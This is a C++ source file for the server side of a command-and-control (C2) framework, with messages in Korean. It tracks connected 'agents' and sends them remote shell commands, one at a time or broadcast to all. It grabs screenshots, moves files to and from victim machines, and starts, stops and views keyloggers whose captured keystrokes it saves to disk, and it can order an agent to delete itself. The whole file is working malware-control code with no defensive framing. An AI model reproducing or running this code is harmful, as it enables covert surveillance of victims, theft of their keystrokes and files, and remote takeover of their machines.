#include "network.hpp"
#include "ui.hpp"
#include <thread>
#include <mutex>
#include <iostream>
#include <fstream>
#include <filesystem>
#include <sstream>
#include <algorithm>

namespace {
std::string trim(const std::string& value) {
    size_t start = value.find_first_not_of(" \t\r\n");
    if (start == std::string::npos) return "";
    size_t end = value.find_last_not_of(" \t\r\n");
    return value.substr(start, end - start + 1);
}

std::filesystem::path get_db_path() {
    std::filesystem::path db_dir("db");
    std::error_code ec;
    std::filesystem::create_directories(db_dir, ec);
    return db_dir / "nyang_sessions.db";
}

std::filesystem::path get_keylog_dir() {
    std::filesystem::path log_dir("logs");
    std::error_code ec;
    std::filesystem::create_directories(log_dir, ec);
    return log_dir;
}

std::filesystem::path get_keylog_index_path() {
    std::filesystem::path db_dir("db");
    std::error_code ec;
    std::filesystem::create_directories(db_dir, ec);
    return db_dir / "keylog_history.csv";
}

std::string resolve_file_destination(const std::string& destination, const std::string& source) {
    std::filesystem::path destination_path(destination);
    bool has_trailing_separator = !destination.empty() &&
        (destination.back() == '/' || destination.back() == '\\');
    std::error_code ec;
    if (has_trailing_separator || std::filesystem::is_directory(destination_path, ec)) {
        return (destination_path / std::filesystem::path(source).filename()).string();
    }
    return destination;
}
}
C2Network::C2Network() : server_socket(INVALID_SOCKET_VAL), is_running(false) {
    load_sessions();
}
C2Network::~C2Network() { stop_server(); }

void C2Network::load_sessions() {
    std::ifstream input(get_db_path());
    if (!input) return;

    std::string line;
    while (std::getline(input, line)) {
        std::istringstream fields(line);
        std::string ip, hostname, username, os;
        if (!std::getline(fields, ip, '\t') ||
            !std::getline(fields, hostname, '\t') ||
            !std::getline(fields, username, '\t') ||
            !std::getline(fields, os)) {
            continue;
        }
        sessions.push_back({INVALID_SOCKET_VAL, ip, false, hostname, os, username,
                            std::chrono::steady_clock::now()});
    }
}

void C2Network::save_sessions() {
    std::ofstream output(get_db_path(), std::ios::trunc);
    if (!output) return;
    for (const auto& session : sessions) {
        if (session.hostname.find('\t') != std::string::npos ||
            session.username.find('\t') != std::string::npos ||
            session.os.find('\t') != std::string::npos) {
            continue;
        }
        output << session.ip << '\t' << session.hostname << '\t'
               << session.username << '\t' << session.os << '\n';
    }
}

bool C2Network::start_server(int port) {
    if (!init_networking()) return false;
    server_socket = socket(AF_INET, SOCK_STREAM, 0);
    if (server_socket == INVALID_SOCKET_VAL) return false;
    int opt = 1;
    setsockopt(server_socket, SOL_SOCKET, SO_REUSEADDR, (const char*)&opt, sizeof(opt));

    sockaddr_in address;
    std::memset(&address, 0, sizeof(address));
    address.sin_family = AF_INET;
    address.sin_addr.s_addr = INADDR_ANY;
    address.sin_port = htons(port);
    if (bind(server_socket, (struct sockaddr*)&address, sizeof(address)) == SOCKET_ERR_VAL) {
        CLOSE_SOCKET(server_socket);
        server_socket = INVALID_SOCKET_VAL;
        return false;
    }
    if (listen(server_socket, 100) == SOCKET_ERR_VAL) {
        CLOSE_SOCKET(server_socket);
        server_socket = INVALID_SOCKET_VAL;
        return false;
    }

    is_running = true;
    accept_thread = std::thread(&C2Network::accept_loop, this);
    return true;
}

void C2Network::broadcast_command(const std::string& cmd) {
    std::lock_guard<std::mutex> lock(session_mutex);
    for (auto& session : sessions) {
        if (session.is_alive) {
            send_packet(session.socket, PacketType::SHELL_CMD, cmd);
        }
    }
}

void C2Network::send_command_to(int index, const std::string& cmd) {
    std::lock_guard<std::mutex> lock(session_mutex);
    if (index < 0 || index >= (int)sessions.size()) return;
    if (sessions[index].is_alive) {
        send_packet(sessions[index].socket, PacketType::SHELL_CMD, cmd);
    }
}

void C2Network::request_screenshot(int index) {
    std::lock_guard<std::mutex> lock(session_mutex);
    if (index < 0 || index >= (int)sessions.size()) return;
    if (sessions[index].is_alive) {
        auto now = std::chrono::system_clock::now();
        auto timestamp = std::chrono::duration_cast<std::chrono::seconds>(now.time_since_epoch()).count();
        std::string local_save_path = "capture_agent" + std::to_string(index + 1) + "_" + std::to_string(timestamp) + ".png";
        pending_downloads[sessions[index].socket] = local_save_path;
        send_packet(sessions[index].socket, PacketType::SCREENSHOT, "");
    }
}

bool C2Network::send_file_to(int index, const std::string& local_path, const std::string& remote_path) {
    std::ifstream input(local_path, std::ios::binary);
    if (!input) return false;

    std::string file_bytes((std::istreambuf_iterator<char>(input)), std::istreambuf_iterator<char>());
    std::string payload = encode_transfer(resolve_file_destination(remote_path, local_path), file_bytes);

    std::lock_guard<std::mutex> lock(session_mutex);
    if (index < 0 || index >= (int)sessions.size()) return false;
    if (!sessions[index].is_alive) return false;
    return send_packet(sessions[index].socket, PacketType::FILE_UPLOAD, payload);
}

bool C2Network::request_file_from(int index, const std::string& remote_path, const std::string& local_path) {
    std::lock_guard<std::mutex> lock(session_mutex);
    if (index < 0 || index >= (int)sessions.size()) return false;
    if (!sessions[index].is_alive) return false;

    pending_downloads[sessions[index].socket] = resolve_file_destination(local_path, remote_path);
    return send_packet(sessions[index].socket, PacketType::FILE_DOWNLOAD, encode_transfer(remote_path, ""));
}

std::vector<AgentSession> C2Network::get_sessions() {
    std::lock_guard<std::mutex> lock(session_mutex);
    return sessions;
}

std::string C2Network::encode_transfer(const std::string& path, const std::string& data) {
    std::string payload;
    uint32_t path_len = static_cast<uint32_t>(path.size());
    payload.resize(sizeof(path_len));
    std::memcpy(payload.data(), &path_len, sizeof(path_len));
    payload += path;
    payload += data;
    return payload;
}

bool C2Network::decode_transfer(const std::string& payload, std::string& path, std::string& data) {
    if (payload.size() < sizeof(uint32_t)) return false;
    uint32_t path_len = 0;
    std::memcpy(&path_len, payload.data(), sizeof(path_len));
    size_t offset = sizeof(uint32_t);
    if (payload.size() < offset + path_len) return false;
    path = payload.substr(offset, path_len);
    data = payload.substr(offset + path_len);
    return true;
}

void C2Network::accept_loop() {
    while (is_running) {
        sockaddr_in client_addr;
        socklen_t addr_len = sizeof(client_addr);
        SocketType agent_socket = accept(server_socket, (struct sockaddr*)&client_addr, &addr_len);

        if (agent_socket == INVALID_SOCKET_VAL) {
            if (!is_running) break;
            continue;
        }

        char ip_str[INET_ADDRSTRLEN];
        inet_ntop(AF_INET, &client_addr.sin_addr, ip_str, INET_ADDRSTRLEN);
        std::string agent_ip(ip_str);
        {
            std::lock_guard<std::mutex> lock(C2UI::get_print_mutex());
            std::cout << "\n\033[1;32m[+] 새 에이전트 연결됨 : " << agent_ip << "\033[0m\n";
        }

        {
            std::lock_guard<std::mutex> lock(session_mutex);
            sessions.push_back({agent_socket, agent_ip, true, "", "", "", std::chrono::steady_clock::now()});
        }
        std::thread agent_thread(&C2Network::handle_agent, this, agent_socket, agent_ip);
        agent_thread.detach();
    }
}

void C2Network::handle_agent(SocketType agent_socket, std::string agent_ip) {
    while (is_running) {
        PacketHeader header;
        std::string payload;
        
        RecvStatus status = recv_packet(agent_socket, &header, payload);
        if (status == RecvStatus::TIMEOUT) continue;
        if (status != RecvStatus::SUCCESS) break;
        {
            std::lock_guard<std::mutex> lock(session_mutex);
            auto it = std::find_if(sessions.begin(), sessions.end(), [&](const AgentSession& session) {
                return session.socket == agent_socket;
            });
            if (it != sessions.end()) it->last_seen = std::chrono::steady_clock::now();
        }

        switch (header.type) {
            case PacketType::SHELL_RESULT: {
                std::lock_guard<std::mutex> lock(C2UI::get_print_mutex());
                std::cout << "\n\033[1;36m[" << agent_ip << "] 명령어 실행 결과 : \033[0m\n" << payload << "\n";
                break;
            }
            case PacketType::SYSTEM_INFO: {
                std::istringstream stream(payload);
                std::string line, user, hostname, os, ip;
                while (std::getline(stream, line)) {
                    auto pos = line.find('=');
                    if (pos == std::string::npos) continue;
                    std::string key = trim(line.substr(0, pos));
                    std::string value = trim(line.substr(pos + 1));
                    if (key == "user") user = value;
                    else if (key == "hostname") hostname = value;
                    else if (key == "os") os = value;
                    else if (key == "ip") ip = value;
                }
                std::lock_guard<std::mutex> lock(session_mutex);
                auto it = std::find_if(sessions.begin(), sessions.end(), [&](const AgentSession& session) {
                    return session.socket == agent_socket;
                });
                if (it != sessions.end()) {
                    it->hostname = hostname.empty() ? ip : hostname;
                    it->os = os.empty() ? "Unknown" : os;
                    it->username = user.empty() ? "unknown" : user;
                    auto duplicate = std::find_if(sessions.begin(), sessions.end(), [&](const AgentSession& session) {
                        return session.socket != agent_socket &&
                               session.ip == agent_ip &&
                               !session.is_alive &&
                               session.hostname == it->hostname &&
                               session.os == it->os &&
                               session.username == it->username;
                    });
                    if (duplicate != sessions.end()) {
                        duplicate->socket = agent_socket;
                        duplicate->is_alive = true;
                        duplicate->hostname = it->hostname;
                        duplicate->os = it->os;
                        duplicate->username = it->username;
                        duplicate->last_seen = it->last_seen;
                        sessions.erase(it);
                        save_sessions();
                    } else {
                        save_sessions();
                    }
                }
                break;
            }
            case PacketType::HEARTBEAT: {
                send_packet(agent_socket, PacketType::HEARTBEAT_ACK, "pong");
                break;
            }
            case PacketType::FILE_STATUS: {
                std::lock_guard<std::mutex> lock(C2UI::get_print_mutex());
                std::cout << "\n[" << agent_ip << "] " << payload << "\n";
                break;
            }
            case PacketType::FILE_DATA: {
                std::string remote_path, file_data;
                if (!decode_transfer(payload, remote_path, file_data)) break;
                std::string local_path;
                {
                    std::lock_guard<std::mutex> lock(session_mutex);
                    auto it = pending_downloads.find(agent_socket);
                    if (it != pending_downloads.end()) {
                        local_path = it->second;
                        pending_downloads.erase(it);
                    }
                }
                if (local_path.empty()) local_path = "received_" + remote_path;

                std::filesystem::path out_path(local_path);
                if (out_path.has_parent_path()) {
                    std::error_code ec;
                    std::filesystem::create_directories(out_path.parent_path(), ec);
                }
                std::ofstream out(local_path, std::ios::binary | std::ios::trunc);
                if (out) {
                    out.write(file_data.data(), static_cast<std::streamsize>(file_data.size()));
                    std::lock_guard<std::mutex> lock(C2UI::get_print_mutex());
                    std::cout << "\n[*] 파일 저장 완료 : " << local_path << "\n";
                } else {
                    std::lock_guard<std::mutex> lock(C2UI::get_print_mutex());
                    std::cout << "\n[!] 파일 저장 실패 : " << local_path << "\n";
                }
                break;
            }
            case PacketType::KEYLOG_DATA: {
                auto now = std::chrono::system_clock::now();
                auto timestamp = std::chrono::duration_cast<std::chrono::seconds>(now.time_since_epoch()).count();
                std::filesystem::path log_path = get_keylog_dir() / ("keylog_" + agent_ip + "_" + std::to_string(timestamp) + ".txt");
                std::ofstream log_file(log_path, std::ios::out | std::ios::trunc);
                std::lock_guard<std::mutex> lock(C2UI::get_print_mutex());
                std::cout << "\n\033[1;33m[" << agent_ip << "] 수집된 키로그 데이터 : \033[0m\n" << payload << "\n";
                if (log_file) {
                    log_file << payload;
                    std::cout << "[*] 키로그 저장 완료 : " << log_path.string() << "\n";
                    std::ofstream index(get_keylog_index_path(), std::ios::app);
                    if (index) {
                        index << agent_ip << ',' << timestamp << ',' << log_path.string() << '\n';
                    }
                } else {
                    std::cout << "[!] 키로그 파일 저장 실패 : " << log_path.string() << "\n";
                }
                break;
            }
            default:
                break;
        }
    }
    CLOSE_SOCKET(agent_socket);
    std::lock_guard<std::mutex> lock(session_mutex);
    for (auto& session : sessions) {
        if (session.socket == agent_socket) {
            session.is_alive = false;
            save_sessions();
            break;
        }
    }
    pending_downloads.erase(agent_socket);
}

void C2Network::stop_server() {
    if (!is_running) return;
    is_running = false;

    if (server_socket != INVALID_SOCKET_VAL) {
        shutdown(server_socket, SHUT_RDWR);
        CLOSE_SOCKET(server_socket);
        server_socket = INVALID_SOCKET_VAL;
    }

    if (accept_thread.joinable()) accept_thread.join();
    std::lock_guard<std::mutex> lock(session_mutex);
    save_sessions();
    for (auto& session : sessions) {
        if (session.is_alive) CLOSE_SOCKET(session.socket);
    }
    sessions.clear();
    pending_downloads.clear();
    cleanup_networking();
}

void C2Network::send_keylog_start(int index) {
    std::lock_guard<std::mutex> lock(session_mutex);
    if (index < 0 || index >= (int)sessions.size()) return;
    if (sessions[index].is_alive) {
        send_packet(sessions[index].socket, PacketType::KEYLOG_START, "");
    }
}

void C2Network::send_keylog_stop(int index) {
    std::lock_guard<std::mutex> lock(session_mutex);
    if (index < 0 || index >= (int)sessions.size()) return;
    if (sessions[index].is_alive) {
        send_packet(sessions[index].socket, PacketType::KEYLOG_STOP, "");
    }
}
void C2Network::remove_session(int index) {
    std::lock_guard<std::mutex> lock(session_mutex);
    if (index < 0 || index >= (int)sessions.size()) return;

    AgentSession session = sessions[index];
    if (session.is_alive) {
        send_packet(session.socket, PacketType::SHELL_CMD, "selfdelete");
        CLOSE_SOCKET(session.socket);
    }

    std::filesystem::path logs_dir = get_keylog_dir();
    for (const auto& entry : std::filesystem::directory_iterator(logs_dir)) {
        if (!entry.is_regular_file()) continue;
        const std::string filename = entry.path().filename().string();
        if (filename.rfind("keylog_" + session.ip + "_", 0) == 0) {
            std::error_code ec;
            std::filesystem::remove(entry.path(), ec);
        }
    }

    pending_downloads.erase(session.socket);
    sessions.erase(sessions.begin() + index);
    save_sessions();
}
void C2Network::send_keylog_view(int index) {
    std::lock_guard<std::mutex> lock(session_mutex);
    if (index < 0 || index >= (int)sessions.size()) return;
    if (sessions[index].is_alive) {
        send_packet(sessions[index].socket, PacketType::KEYLOG_VIEW, "");
    }
}